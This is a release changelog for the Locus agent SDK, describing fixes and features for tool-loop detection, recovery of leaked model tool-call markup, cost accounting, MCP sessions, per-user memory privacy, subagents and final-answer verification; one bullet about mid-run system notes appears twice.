- **A tool loop is warned about before it stops the run, and only a real
  loop counts.** A loop is now the same step — calls by name and arguments,
  *and their results* — repeated back to back with nothing in between, or the
  same cycle of steps (A, B, A, B, …) repeated whole. A re-read between other
  work, a repeat whose result changed and the same tool with other arguments
  are progress. Steps made only of read-only tools (`read`, `ls`, `glob`,
  `grep`, …) need one repeat more than `tool_loop_threshold`. When a loop
  reaches its threshold the model gets a `[Repeated tool call]` note naming
  the call and asking for another approach; the run stops with `tool_loop`
  only if the loop repeats once more. `AgentState.has_tool_loop` still
  reports detection; `AgentState.tool_loop_persists` is what stops a run.
- **The completion check counts a fused check.** An edit that ran a check
  command as `then_run` is an edit and a check at once for
  `edits_unchecked`; one whose command was skipped is still unchecked.

### Fixed

- **A cached Claude run is no longer counted as nearly free.** Anthropic's
  `cache_read_input_tokens` and `cache_creation_input_tokens` sit beside
  `prompt_tokens`, and spend left them out, so `cost_usd` and `max_cost_usd`
  saw only the uncached tail of each request. They are now priced at
  Anthropic's multiples of the input price (reads 0.1x, writes 1.25x).
  With `prompt_cache=True` every turn is sent as a block list, so a turn the
  rolling breakpoint has moved past is byte-identical to how it was cached.

- **An empty reply mid-task no longer ends the run as `complete`.** A reply
  with no text and no tool call, in a turn that had called tools, got a
  tool-less "give your final answer" call, so a model that lost one call to
  the provider (a reasoning-only turn, a call left in the reasoning channel)
  wrote "the system requested my final answer before I could make the edits"
  and the run was reported complete with nothing changed. The first such reply
  in a turn is now sent back with the tools (`[Empty reply]`); the tool-less
  final-answer call remains the fallback for a second one, and for a turn that
  has called no tool yet.
- **A subagent stopped by its spend budget reports `cost_budget`**, not
  `complete`: the runtime's copy of the stop-reason list had drifted from the
  agent's and lacked it. Both now read one list, `locus.agent.result.STOP_REASONS`,
  derived from `StopReason`.
- **A tool call a model writes in its own markup is made, not taken for the
  answer.** DeepSeek V4 through OpenRouter answered with
  `<｜DSML｜tool_calls><｜DSML｜invoke name="edit">…` in the message body and
  no structured call; the loop read it as the final answer and the run ended
  with the edit never made. A model family now declares the markup it leaks
  (`ModelProfile.leaked_tool_call_formats`): DeepSeek's DSML and its
  V3/V3.1 `<｜tool▁calls▁begin｜>` form, Hermes/Qwen `<tool_call>{json}`,
  Qwen3-Coder's `<function=…>` XML, Kimi K2's tool-call section and GLM's
  `<arg_key>`/`<arg_value>` pairs. The loop recognises those even for a
  model with native tool calling (`locus.agent.leaked_tool_calls`), but only
  when the whole message after any leading prose is one such block and every
  call names a registered tool with declared arguments and its required
  ones; one bad call rejects the block. The markup is replaced by the
  structured call in the conversation. `AgentConfig.leaked_tool_call_formats`
  overrides the profile (`[]` turns it off), as does `text_tool_calls="off"`.
  A resumed turn recovers text calls the same way as the first pass.
- **A leaked call is made wherever the reply puts it.** In real runs on
  `litellm:openrouter/deepseek/deepseek-v4-pro` the DSML never reached the
  recovery above: DeepSeek left its call at the end of the reasoning channel,
  so the reply had no body; the second empty reply made the loop ask for a
  final answer with the tools taken away, and with nothing to call the model
  wrote its call as DSML, which became the run's answer — and every
  continuation the completion check sent got the same. Now a reply with no
  body whose reasoning ends in the model's markup is that call, and a reply
  to the no-tools final-answer request that is a call is the turn's tool
  step (the request is dropped from the history). An iteration-limit summary
  that is a call falls back to the last answer or the deterministic summary.
- **A call cut off by the output limit is asked for again.** A reply that
  opens one of the model's call blocks and never closes it — a large `write`
  stopped at `max_tokens` — was taken for the final answer. The model is now
  sent back with an automated user-role note to make the call again, smaller
  if it was cut off (`locus.agent.leaked_tool_calls.unfinished_leaked_tool_call`),
  up to twice in a row before the reply is taken as it is.
- **`requests_changes` recognises task prompts it missed.** It read only a
  change verb at the start of a sentence, and sentences ended only at `.!?;`,
  so a spec written one requirement a line ("…\nMake the library directory
  count as a media root"), a prompt opening "Let people ask…", a stated
  requirement ("The response must contain the totals") and an interface
  section ("- `generation_dir()`: the live generation's directory") all read
  as questions, and a run that changed nothing on them was never sent back.
  Lines are now clauses, more change verbs count (not those that as often ask
  for information, such as "show" or "review"), and requirement sentences,
  interface items and "Done when:" lines count unless the prompt opens by
  asking.
- **`explains_no_change` no longer takes the run's own stop for a reason.**
  "The system requested my final answer before I could make the edits" and
  "I ran out of iterations" matched its "could not" / "unable to" patterns,
  so a run that stopped mid-task was accepted as having explained itself.
- **Compaction keeps the user's request verbatim even after an automated
  note.** The summariser pinned the newest user-role message as "the user's
  latest request", and a verifier's feedback or a continuation note is
  user-role, so the real request could be folded into the summary. Messages
  the loop writes (`locus_automated_note`, or turn-only) are no longer taken
  for it.
- **A `NoToolCalls` termination condition no longer ends a run the verifier
  just sent back.** The reply being sent back counted as the last turn
  without tool calls, so the next iteration stopped before the model could
  act on the feedback.
- **A mid-run system note no longer replaces the agent's instructions on
  Anthropic models.** The agent loop adds system-role notes partway through a
  run (iteration-limit notice, grounding and verification reminders, the
  final-answer nudge), and the Anthropic adapter sent the *last* system
  message as `system` — so after the first note the model ran without its
  real instructions. Every native adapter now maps system messages the same
  way: the leading ones (instructions, then a recalled-memory block) form the
  system prompt in order, and a later one stays at its position as user-role
  guidance. On Anthropic and Bedrock it is a `<system-note>` text block in
  the user turn there, merged with adjacent user turns so roles alternate and
  tool results still open the turn after their tool calls; OpenAI, Azure and
  Gemini keep their `[System guidance]` user note. With `prompt_cache=True`,
  Anthropic marks both the instructions block and the last system block, so a
  memory block that changes per turn does not cost the instructions their
  cache hit. Bedrock no longer hoists mid-run notes into `system`, and now
  sends parallel tool results in one user turn, as Converse requires. On
  OpenAI-compatible endpoints a memory block now joins the opening system
  message instead of becoming a user note before the prompt.

- **A mid-run system note no longer replaces the agent's instructions on
  Anthropic models.** The agent loop adds system-role notes partway through a
  run (iteration-limit notice, grounding and verification reminders, the
  final-answer nudge), and the Anthropic adapter sent the *last* system
  message as `system` — so after the first note the model ran without its
  real instructions. Every native adapter now maps system messages the same
  way: the leading ones (instructions, then a recalled-memory block) form the
  system prompt in order, and a later one stays at its position as user-role
  guidance. On Anthropic and Bedrock it is a `<system-note>` text block in
  the user turn there, merged with adjacent user turns so roles alternate and
  tool results still open the turn after their tool calls; OpenAI, Azure and
  Gemini keep their `[System guidance]` user note. With `prompt_cache=True`,
  Anthropic marks both the instructions block and the last system block, so a
  memory block that changes per turn does not cost the instructions their
  cache hit. Bedrock no longer hoists mid-run notes into `system`, and now
  sends parallel tool results in one user turn, as Converse requires. On
  OpenAI-compatible endpoints a memory block now joins the opening system
  message instead of becoming a user note before the prompt.

## [2.18.3] - 2026-09-29

### Added

- **`hold_tool_step_text`** (with `hold_final_answer_tokens`): the text of a
  call that turned out to be a tool step is dropped from the stream instead of
  released, so a streaming UI shows only the verified final answer. The model
  keeps its words in its history; tool-call chunks and tool events still stream.

## [2.18.2] - 2026-09-29

### Removed

- **The `security` extra.** `locus-sdk-security` is not published to PyPI,
  so `pip install "locus-sdk[security]"` could not resolve. Install the
  package from the repository instead:
  `pip install "git+https://github.com/oracle/locus#subdirectory=packages/locus-sdk-security"`.
  The release workflow still builds it and checks that it installs next to
  the core wheel, but no longer tries to upload it — the upload is what failed
  the 2.17.0 and 2.18.1 release runs after the core package had published.

### Changed

- The README cites GSAR as the paper Locus's grounding layer is based on, and
  the repository has a `PROVENANCE.md`.

## [2.18.1] - 2026-09-29

### Added

- **`AgentConfig.final_answer_fallback`** — async `(draft, ctx, feedback) ->
  str | None`, called when the final-answer verifier rejects a draft and no
  replan is left. Returned text replaces the draft as the run's answer, the
  assistant message in state and checkpoints, and — with
  `hold_final_answer_tokens` — the only content streamed, so a user never sees
  an answer the verifier refused. `FinalAnswerVerificationEvent.replaced` says
  it happened. `None`, or a fallback that raises, keeps the draft; a verifier
  that raised (fail-open) is never replaced.

- **First-class subagents: `run_subagent` / `Agent.run_subagent`.** A tool
  body (or a harness) can now spawn an isolated child loop — fresh
  conversation, its own system prompt, an *explicit* tool allowlist, never
  the parent's toolset by inheritance — and get back a `SubagentResult`
  with the child's final text, usage, iterations, and stop reason.

  What makes it first-class rather than "construct an `Agent` in a tool
  body yourself" is the plumbing a hand-rolled child silently lacks:

  - *Usage rolls up.* The child's token counters fold into the calling
    run's `AgentState`, so the parent's `token_budget` and its
    `TerminateEvent.usage` keep counting delegated spend as spend.
  - *Cancellation propagates.* Cancelling the parent run — `cancel()` or
    `cancel(thread_id=...)` — stops its running children,
    and a child winding down never un-cancels the parent (the loop clears
    its signal in `finally`; a naively shared event would have handed
    that clear to the parent).
  - *Events are observable.* Every child event reaches the `on_event`
    callback and the SSE bus, stamped with the child's `agent_name`, so a
    front end can render nested activity instead of a silent gap.
  - *Not a gate bypass.* A `gate_tool`-wrapped tool carries its gate with
    it into any allowlist, a process-global harness policy is consulted
    from inside tool bodies regardless of which loop calls them, and
    per-agent `HookProvider` policies attach to the child via `hooks=`.

  Parallel children compose with plain `asyncio.gather`; children spawned
  by parallel tool calls are already capped by the parent executor's
  `max_concurrency`. The deepagent `task_tool` now rides on this primitive
  instead of its own hand-rolled child loop, so deepagent subagents gain
  the rollup, the cancellation linkage, and the event attribution for free.

## [2.18.0] - 2026-09-29

### Fixed

- **Streamed chat-completions runs report usage again.** With
  `stream_tokens=True` on an OpenAI chat-completions model,
  `TerminateEvent.usage` came back `None` while the identical non-streamed
  run reported full token counts — so `max_cost_usd` never tripped and usage
  accounting read zero. OpenAI only sends the trailing usage chunk on a
  stream when asked via `stream_options={"include_usage": True}`, and
  `stream()` never asked. `stream()` now requests it by default; a
  caller-supplied `stream_options` still reaches the API verbatim, and
  `OpenAIModel(stream_usage=False)` omits it for an OpenAI-compatible server
  that rejects the field. (OpenRouter always sends usage on the last SSE
  chunk and ignores the field, so it was unaffected.)
- **`max_cost_usd` works on DeepSeek V4, directly or through OpenRouter.** The
  price table had no DeepSeek entry, so an `Agent(max_cost_usd=...)` on
  `openrouter:deepseek/deepseek-v4-flash` (or `deepseek:deepseek-v4-flash`)
  was refused at construction ("needs prices"). See Added.
- **A `provider:` prefix no longer hides a model's metadata.** `metadata_for`
  stripped only `openai:` / `anthropic:`, so `"openrouter:deepseek/..."`,
  `"vllm:qwen3.6-35b"` and every other OpenAI-compatible routing prefix
  missed the table, while the same model passed as a built `OpenAIModel`
  (whose `config.model` carries no prefix) found it. Every prefix in
  `locus.models.providers.COMPATIBLE_PROVIDERS` is now stripped, so a string
  id and the model object resolve to the same entry.
- **Structured-output repair no longer lands in the result state, and is
  metered.** `output_schema` repair appended each `[Schema Repair]` prompt and
  each invalid attempt to the state returned on `AgentResult.state`, so a
  caller that persisted or continued from it carried the repair exchange in
  the conversation; and the repair calls' tokens were never counted. The
  exchange is now kept local to the repair calls, and their usage is added to
  the run's counters (and so to `metrics` and cost).

### Added

- **DeepSeek V4 metadata and prices.** OpenRouter slugs
  `deepseek/deepseek-v4-flash`, `deepseek/deepseek-v4.1-flash`,
  `deepseek/deepseek-v4-pro` (OpenRouter's listed prices, 2026-09-28) and
  DeepSeek's own `deepseek-flash`, `deepseek-v4-flash`, `deepseek-v4-pro`
  (peak rates, so a budget never under-counts). OpenRouter routes to hosts
  whose prices differ; a cap that must never under-count should register
  the ceiling it accepts.
- **`locus.models.metadata.model_id_of(model)`.** The slug a model object is
  called with (`config.model`, else `model.model`), resolved through
  proxies — a `FallbackChain`, or a caller's per-turn view that forwards
  `__getattr__`. The agent uses it to find a model object's prices and
  context window.
- **Pluggable final-answer verifier.** `Agent(final_answer_verifier=fn)` with
  `async fn(draft: str, ctx: FinalAnswerContext) -> str | None` runs on every
  final answer in auto completion mode — whether or not a tool was called
  (the grounding evaluator only runs after a tool call), on the first pass
  and after an approval `resume()`. `None` accepts; text rejects the draft and
  is fed back to the model for another attempt, up to
  `final_answer_verifier_max_replans` (default 1; 0 = judge only). When they
  run out, the last draft is returned. Each verdict is a
  `FinalAnswerVerificationEvent` (`passed`, `attempt`, `replanning`,
  `feedback`, `error`). A verifier that raises fails open (the draft is
  accepted, `error` is set, a warning is logged). `ctx` carries the run
  identity, the prompt, the messages, the tool executions and the attempt.
  The rejected draft and the feedback are turn-only: the model sees them for
  the rest of the turn; checkpoints, `AgentResult.state` and memory
  extraction never do (`locus.agent.verification.EPHEMERAL_MESSAGE_KEY`).
  Off by default.
- **`hold_final_answer_tokens`.** With `stream_tokens=True` and a verifier,
  each model call's content chunks are held until the call ends: released at
  once for a tool step or an accepted (or replan-exhausted) answer, dropped
  for a rejected draft — so a streaming UI never shows a draft the verifier
  sent back. Reasoning chunks still stream live. Chunks of a call an
  after-model hook discarded (`retry`) are dropped too. Default off.
- **`AfterModelCallEvent.retry_feedback`.** With `retry = True`, a hook can
  say why: the text is appended (as a user-role note marked automated) to the
  messages of the re-call only — never to the run's state. `retry` alone
  still re-calls blind, as before.
- **Skills a host routes in code.** `SkillsPlugin(skills, active=[...])`
  puts the named skills' instructions in front of every model call (a system
  message after the system prompt, never written to the run state or a
  checkpoint), without the model having to call the `skills` tool. With
  `active` the catalog and the `skills` tool are off by default
  (`catalog=True` keeps them). Unknown names raise.
- **`allowed-tools` can be enforced.** `SkillsPlugin(...,
  enforce_allowed_tools=True)` cancels any tool call outside the union of the
  lists the active skills declare, before the tool runs, and tells the model
  which tools it may use. Skills that declare no list add no tools; with no
  declared list there is no limit. Off by default (advisory, as before).
- **`SkillsPlugin(show_paths=False)`** keeps skill directories out of the
  catalog, activation responses and resource listings — a server's file
  layout is not something the model needs.
- `SkillsPlugin.get_tools()` returns the `skills` tool when the catalog is on,
  so the plugin works the same from `AgentConfig.plugins` as from
  `AgentConfig.skills`.

### Changed

- `metadata_for("<compatible-prefix>:<slug>")` now resolves `<slug>`: e.g.
  `Agent(model="vllm:qwen3.6-35b")` picks up the seeded context window and
  gets the token-counting `LLMCompactor` instead of the message-count
  `SlidingWindowManager`, as `Agent(model=get_model("vllm:qwen3.6-35b"))`
  already did.

## [2.17.0] - 2026-09-28

Hardening for multi-user, multi-turn, human-approval chat
products built on one shared `Agent` instance. The core runtime also ships
without the security-domain tooling, which is now a separate, opt-in
distribution (see Changed).

### Fixed

- **A memory `namespace_resolver` returning `None` no longer pools users
  (privacy).** `LLMMemoryManager(namespace_resolver=...)` treated `None` as
  "use the fixed `namespace_prefix`", so every run the resolver declined — e.g.
  each anonymous visitor — wrote to and recalled from ONE shared namespace,
  leaking one user's memories into another's prompt. `None` now means no
  memory for that run: no recall, no injection, no extraction. See Changed.
- **Per-run MCP headers are never persisted (security).** The documented
  `agent.run(..., metadata={"mcp_headers": {"Authorization": "Bearer …"}})`
  path wrote the bearer token into the run state, so every checkpoint (and
  `AgentResult.state`, the server's pending-interrupt view, hook-visible
  `run.metadata`) carried it. Ephemeral metadata keys — `mcp_headers` and any
  custom `MCPClient.metadata_headers_key` — are now split off at run start and
  carried on the run's in-memory context only: MCP clients (and tools, via
  `ctx.ephemeral_metadata`) still receive them, while state, checkpoints,
  events and hook `run.metadata` never do. A new turn on a checkpoint written
  by an earlier release drops the stale key on its next save. An in-process
  `resume()` reuses the paused run's headers; a cross-process resume passes
  `metadata={"mcp_headers": …}` again.
- **An unreachable MCP server is a typed tool error when a session opens.**
  Opening a per-identity session (or re-opening the default one) to a server
  that is down raised the transport's `httpx.ConnectError`; it now raises
  `MCPConnectionError`, as a connection lost mid-request already did.
- **Closing `Agent.run()` closes the run.** `aclose()` on the generator (or an
  early exit from `contextlib.aclosing(agent.run(...))`) left the inner run
  suspended until garbage collection, so its `finally` — run bookkeeping, the
  final checkpoint — ran late or never. The run is now closed before
  `aclose()` returns; `arun()` and `resume()` close theirs on early exit too.
- **MCP per-identity sessions no longer pile up.** Sessions were keyed by the
  full headers with no idle expiry, so a fresh JWT per turn opened a new
  session every turn and left the old ones open until `max_sessions` evicted
  them. See `session_key` / `session_idle_ttl` under Added; a session reused
  under a key always sends the request's current headers.

- **The long-term memory block is never checkpointed.** A memory manager's
  injected `[Long-term Memory]` block was saved into the thread's checkpoint
  (and the run's result state) with the rest of the messages. It is now
  ephemeral: present for every model call of the turn, stripped before every
  checkpoint save and from `AgentResult.state`, and never passed to the
  extractor. A `resume()` rehydrated from a checkpoint re-injects a fresh block
  for the rest of the turn.
- **Concurrent runs on one Agent no longer share per-run state.** `arun` read
  the final state off the agent after its awaits, so under `asyncio.gather`
  run B returned run A's state and tool executions. Per-run state (final
  state, cancel signal, termination-condition clock, unverified-writes flag,
  hook-emitted events) now lives on a per-run context owned by that run; one
  Agent is safe for concurrent runs on different threads.
- **`resume()` is keyed strictly by `thread_id` (security).** It preferred the
  agent's most recent in-memory interrupt over the thread it was given:
  `resume(thread_id="A")` performed thread B's held booking with B's
  arguments. Paused runs are now held per thread and a resume only ever
  continues the thread it names (from memory, or rehydrated from the
  checkpointer).
- **Resuming before an approval is decided no longer folds the raw
  `__interrupt__` JSON as the tool result.** `resume(..., perform_dangling=True)`
  raises `ApprovalPendingError` instead and leaves the thread paused — nothing
  is folded, yielded or checkpointed.
- **A new message on a checkpointed thread starts a new turn.** The loaded
  state used to be continued verbatim: the iteration counter climbed across
  turns (with `max_iterations=3`, every turn from the third ended
  `max_iterations`), tool-loop detection and `@tool(idempotent=True)` reuse
  spanned turns, a terminal tool in one turn ended the next before the model
  ran, and the first turn's metadata and callable `system_prompt` were frozen
  for the life of the thread. See *Changed* for the exact semantics.
- The approved call performed by `resume(..., perform_dangling=True)` now
  receives a `ToolContext` carrying the run's invocation metadata (it received
  none).
- **Evaluation: a case that checks nothing no longer passes.** An `EvalCase`
  with no expectations and no rubric passed with score 1.0 and zero checks. It
  now fails with the single check `has_expectations: False` (score 0.0). A
  rubric case run through the synchronous `EvalRunner.run()` (which cannot call
  a judge) fails with `rubric:requires_arun` instead of ignoring the rubric.
- **Evaluation: an unreachable judge stops `EvalRunner.arun()`.** It was
  caught and recorded as an ordinary failed case, contradicting
  `LLMJudge.score`'s contract that an unusable judge raises. It now propagates
  as `JudgeUnavailableError` and the cases still in flight are cancelled.
- **Evaluation: a failed case can no longer score 1.0.** A judged score
  replaced the case score even when structural checks failed
  (`passed=False, score=1.0`), inflating `avg_score`. See *Changed* for the
  combination rule.
- **Evaluation: `max_duration_ms` is a real timeout.** It was only compared
  after the run returned, so a hung agent hung the whole suite. The run is now
  cancelled at the budget (`arun`) or abandoned on a daemon thread (`run`,
  since a synchronous call cannot be interrupted) and the case is reported
  `timed_out`. The post-hoc `within_duration_budget` check is kept.
- `check_trajectory` names the steps that are actually missing when a step
  repeats: `(["a", "b"], ["a", "b", "a"])` reported `['a', 'b', 'a'] did not
  follow` instead of `['a']`.

- **An MCP server that is down no longer kills the run.** The transport was
  entered in the run's own task, so a refused connection cancelled the run with
  `CancelledError`, and closing it anywhere else logged "Attempted to exit
  cancel scope in a different task" at shutdown. Each MCP session now runs in a
  task of its own: a server down at attach is logged and skipped and retried on
  a later run (`MCPClient.reconnect_interval`), a server that dies mid-call
  fails that call with `MCPConnectionError` — an ordinary tool error; the run
  continues — and the next call reconnects. A request whose server died while
  streaming its response (which the SDK leaves pending forever) is detected by
  a liveness ping (`liveness_interval`). A genuine cancellation of the run
  still propagates.
- **`CredentialPoolModel` rotates on the streaming path.** `stream()` only
  guarded the call that creates the generator, which never raises, so a 429 on
  the opening request was never rotated. It now rotates on any rotatable error
  before the first chunk and re-raises after it.
- **`AnthropicModel.stream()` sends what `complete()` sends.** It dropped
  `temperature`, prompt caching (system prompt and tool catalog
  `cache_control`) and `response_format`, and its usage lacked the
  `cache_creation_input_tokens` / `cache_read_input_tokens` counters.
- **`FallbackChain` reports which tier served each call.** `last_tier` was
  one attribute shared by every call on the chain, so under concurrency it
  described whichever call finished last, and nothing told a caller which tier
  answered *its* call. See `ServedTier` under Added.
- **One `LLMMemoryManager` can serve every user.** Its namespace was fixed at
  construction, so scoping memories per user meant a manager per user — each
  with its own background-extraction semaphore (no global bound) and its own
  queue that `Agent.drain_memory()` did not drain. See `namespace_resolver`
  under Added.
- **`MCPClient` works on mcp 2.x.** `locus[mcp]` accepts `mcp>=1.0`, so a
  fresh install resolves mcp 2.x, whose models renamed `isError`,
  `structuredContent`, `inputSchema`, `outputSchema` and `mimeType` to
  snake_case. The client read the camelCase attributes only, so on mcp 2.x a
  server's `isError=True` result reached the model as a success, structured
  content and output schemas were dropped, and every MCP tool was attached
  with an empty parameter schema. Fields are now read under either spelling.
- **The MCP client's real-server tests run in CI again.** The loopback server
  behind `tests/unit/test_mcp_fidelity.py` and
  `test_mcp_secrets_and_sessions.py` imported `mcp.server.fastmcp`, which
  mcp 2.x removed, so once CI's `pip install` resolved mcp 2.x both modules
  skipped — which is how the defect above shipped unnoticed. The server
  now builds on `MCPServer` (mcp 2.x) or `FastMCP` (mcp 1.x); the full-deps CI
  jobs set `LOCUS_REQUIRE_MCP_SERVER_TESTS=1` so a missing dependency fails
  instead of skipping; and the 3.13 test job re-runs the MCP client suites
  against mcp 1.x, so both supported majors are exercised against a real
  server.

### Added

- **`MCPClient(session_key=..., session_idle_ttl=...)`.** `session_key(rctx,
  headers)` chooses the per-identity session — e.g. the verified principal of
  a JWT — so rotating tokens for one user share one session (which sends the
  latest token). `session_idle_ttl` (default 300 s, `None` disables) closes
  sessions idle that long, from a background sweep. `max_sessions` now closes
  the least recently used *idle* session first. Opens and closes are logged at
  INFO and counted in `MCPClient.session_stats` (`opened`, `closed`, `live`).
- **`BeforeToolCallEvent.secret_arguments`.** Arguments a hook merges into the
  tool invocation only: the tool receives them, but they never reach
  `state.tool_executions`, checkpoints, messages, events or
  `on_after_tool_call` (and are redacted from the event's `repr`). For a
  confirmation token or credential a hook injects that must not be persisted.

- **Background memory extraction.** `LLMMemoryManager(extract_mode="background")`
  runs extraction as a tracked task after the turn's final event, so a chat no
  longer pays the extractor's latency before its stream closes. Jobs of one
  namespace run in order (two turns of one user never race their writes),
  `max_concurrent_extractions` (default 4) bounds how many run at once,
  failures are logged and emitted as `memory.manager.extract_failed` (never
  raised into a finished run), and `await manager.drain()` /
  `await agent.drain_memory()` flush them at shutdown. `run_sync` drains
  before closing its loop. The default stays `"inline"`.
- `ApprovalPendingError` (`locus`, `locus.core`, `locus.core.errors`), with
  `thread_id`, `interrupt_id`, `question` and the gate's `metadata`.
- `Agent.cancel(thread_id=...)` cancels only the in-flight run(s) on that
  thread; `cancel()` keeps its meaning (cancel everything, or the next run if
  none is running) and now returns how many runs it signalled.
- `Agent.resume(..., metadata=...)` sets the resumed segment's invocation
  metadata; `Agent.pending_interrupts()` lists the threads paused in memory.
- **Run context on hook events.** Every hook event has a read-only
  `event.run` (`locus.RunInfo`: `run_id`, `thread_id`, read-only `metadata`,
  `agent_name`), so a hook on a shared agent can tell users apart without
  context variables.
- **UI-only side channel from hooks.** `event.emit(CustomEvent(name=..., data=...))`
  on a tool or model hook event yields a `locus.CustomEvent` from
  `Agent.run()` right after the hook (after the matching `ToolCompleteEvent`
  for `on_after_tool_call`). It never reaches the model, the conversation or
  the checkpoint, and is stamped with the run's `run_id`, `thread_id` and the
  tool call id.
- **`AgentServer`**: `POST /resume {thread_id, response?, decision?,
  perform_dangling=true, metadata?}` continues one paused thread (SSE) —
  `409` with the pending interrupt when the approval is undecided, `404` when
  the caller has no such paused thread. New constructor options:
  `metadata_resolver(request, principal)` supplies trusted metadata that
  overrides client `metadata` on `/invoke`, `/stream` and `/resume`;
  `decision_handler(request, principal, thread_id, decision)` records a
  `/resume` decision (e.g. in an approval store); `stream_tokens=True`.

- **MCP results keep more than their text.** A tool from `MCPClient` now
  returns the server's `structuredContent` on `ToolCompleteEvent.structured_content`
  (the model still reads the text), turns `isError` into the call's error
  (`ToolCompleteEvent.error` is set and the model sees `Error: …`), embeds image
  content as Locus image segments and passes every non-text block through on
  `ToolCompleteEvent.content_blocks`. `list_tools()` includes `outputSchema`,
  `title` and `annotations`, and `Tool.output_schema` keeps the schema.
  `MCPClient.call_tool_result()` returns all of it as an `MCPToolResult`;
  `call_tool()` still returns the text.
- **Tool progress on the event stream.** `ToolProgressEvent(tool_call_id,
  tool_name, progress, total, message)` arrives live between a call's start and
  completion. MCP `notifications/progress` are surfaced automatically; any tool
  declared `@tool(emits_progress=True)` can send them with
  `locus.tools.report_progress()`.
- **`ToolOutput`**, a `str` that also carries `structured_content`,
  `content_blocks` and `is_error`, so any tool can return data for the
  application alongside text for the model.
- **One MCP client, many users.** `MCPClient(headers=…)` sends custom headers;
  per-run headers come from run metadata (`agent.run(..., metadata={"mcp_headers":
  {"Authorization": "Bearer <user token>"}})`) or from a `headers_provider`
  called per request with an `MCPRequestContext` (run metadata, tool name, call
  id). Each distinct identity gets its own MCP session (`max_sessions`, LRU), so
  sessions are never shared between users.
- **MCP tool allowlists.** `MCPClient(allowed_tools=[…])` and
  `tool_filter=predicate` decide which tools are listed, attached and callable
  (`MCPToolNotAllowedError` otherwise).
- **`FallbackChain`** (`locus.models.fallback`): a `ModelProtocol` over an
  ordered list of models. Provider failures (429, 5xx, 529/overloaded, timeouts,
  dropped connections, auth/billing, unknown model) move the call to the next
  tier; request errors (context overflow, a 400 no provider would accept) are
  raised at once. Streaming fails over only before the first chunk and never
  splices two providers into one reply; `first_chunk_timeout` and
  `complete_timeout` bound a slow tier. Each tier has a `CircuitBreaker`
  (failures within a window open it for a cooldown, then one half-open probe).
  Tier switches and breaker transitions go to an `on_event` callback, the
  telemetry bus (`model.fallback`, `model.fallback.breaker`) and
  `FallbackChain.metrics`.
- **`locus.testing.check_model_conformance(model)`** checks the behaviours the
  agent loop relies on — text, a schema-conformant tool call, a tool-result
  round trip, streamed text and a streamed tool call — so every fallback tier
  can be verified before it takes traffic.
- **`ServedTier` / `served_tier()` (`locus.models.fallback`).** Each
  `FallbackChain` call reports the tier that served it: `complete()` returns
  the response annotated with `response.metadata["fallback"]`
  (`{"tier", "model", "attempts"}`), and `complete()` and `stream()` publish a
  `ServedTier` to the calling context, read with `served_tier()`.
  `ModelResponse` gains a client-side `metadata` dict (never sent to a model).
- **`LLMMemoryManager(namespace_resolver=...)`.** `(run: RunInfo) -> prefix`
  resolves the namespace per run from its metadata
  (`lambda run: ("users", run.metadata["user_id"])`), so one shared manager
  keeps users apart while `max_concurrent_extractions` bounds all of them and
  one `drain()` flushes all of them. A resolver that raises skips memory for
  that run rather than fall back to a shared namespace. `manager.scoped(prefix)`
  scopes direct `retrieve` / `save` calls the same way; the fixed
  `namespace_prefix` constructor is unchanged.

### Changed

- **Security-domain tooling is a separate distribution, `locus-sdk-security`.**
  The core `locus-sdk` wheel ships the control runtime only. The AI red-team
  probes and job verbs (`red_team` / `assure` / `monitor`, `Target`), the
  inference fingerprinting tools, the scanner, the threat-intel / SIEM / EDR /
  AWS-posture adapters, `SecurityContext`, the SOC analyst factory, the IR
  playbooks, the `SecurityAdapter` contract and its conformance kit moved to
  `packages/locus-sdk-security/` in this repo and import as
  `locus_security`. Install with `pip install locus-sdk-security`;
  `pip install "locus-sdk[security]"` still works and now installs it (with
  boto3 for the AWS tools). Their notebooks (73-80, 82), the threat scenarios,
  the vendor-integration gists and the playbook YAML moved with them, under
  `packages/locus-sdk-security/examples/`.
- **The grounding and verification layer lives in `locus.control`.** `Evidence`,
  `Indicator`, `Severity`, the taxonomy enums, `ground_finding` /
  `ground_fingerprint` / `is_finding` / `Abstention`, and `verify` with its
  skeptics now sit next to the admission gate that weighs them, in
  `locus.control` (modules `admission`, `audit`, `policy`, `governed`,
  `findings`, `grounded`, `taxonomy`, `verification`). The grounding benchmark
  is `python -m locus.reasoning.grounding_eval`. The lazy top-level names
  (`locus.Evidence`, `locus.ground_finding`, …) resolve from `locus.control`.
- **`locus.security` is now a compatibility shim** (removal planned for 3.0).
  Every name it exported still imports: the grounding / verification names
  resolve from `locus.control` and emit `LocusDeprecationWarning`; the domain
  names resolve lazily from `locus_security` when it is installed and raise an
  `ImportError` naming `pip install locus-sdk-security` when it is not.
  Submodule paths (`locus.security.policy`, `locus.security.redteam.probes`, …)
  alias the same module objects, so `mock.patch` targets keep working.
  Migrate with `from locus.control import Evidence, Severity, ground_finding`
  and `from locus_security import Target, red_team`.
- `LLMMemoryManager`: a `namespace_resolver` returning `None` now skips memory
  for that run (like a resolver that raises) instead of falling back to
  `namespace_prefix`. To keep the old behaviour, return the prefix explicitly
  (`lambda run: ... or ("locus_memory",)`). Managers built without a resolver
  are unchanged: they still use the fixed `namespace_prefix`.
- `Agent.run()` and `Agent.resume()` are annotated as
  `AsyncGenerator[LocusEvent, None]` (was `AsyncIterator`), so
  `contextlib.aclosing(agent.run(...))` type-checks without a cast.
- Hook `event.run.metadata` and `ctx.invocation_metadata` no longer contain
  `mcp_headers` (or a client's custom `metadata_headers_key`); read them from
  `ctx.ephemeral_metadata` / `ctx.get_metadata("mcp_headers")` in a tool, or
  from `MCPRequestContext.metadata` in a `headers_provider`.

- A checkpoint written by this release holds no memory block, and one
  written by an earlier release loses its block on the next save. Code that
  read recalled memories back out of `AgentResult.state.messages` must read the
  store (`manager.retrieve()`) instead.
- **New-turn semantics on a checkpointed thread.** Kept: messages and provider
  continuation state. Started afresh per turn: `run_id`, `iteration`,
  `tool_executions`, `reasoning_steps`, `confidence`, `tool_history`, `errors`,
  and the token/cost counters (so `token_budget`, `max_cost_usd` and
  `AgentResult.metrics` are per turn; the checkpoint no longer accumulates
  thread-lifetime token totals — sum per-turn results if you need them).
  The new run's `metadata` is merged over the thread's (new keys win) and the
  leading system message is re-evaluated from `system_prompt`. Resume after an
  interrupt is unchanged: it continues the same turn.
- `AgentState.last_tool_calls` (and so `called_terminal_tool`) only looks at
  the current turn — it stops at the most recent user message.
- `resume()` without `thread_id` raises `RuntimeError` when more than one run
  is paused in memory, instead of resuming the most recent one.
- A new `run()` on a thread discards that thread's in-memory interrupt (the
  new turn's checkpoint is the thread's state from then on).
- `Agent.is_cancelled` reports only a pending cancel-all.
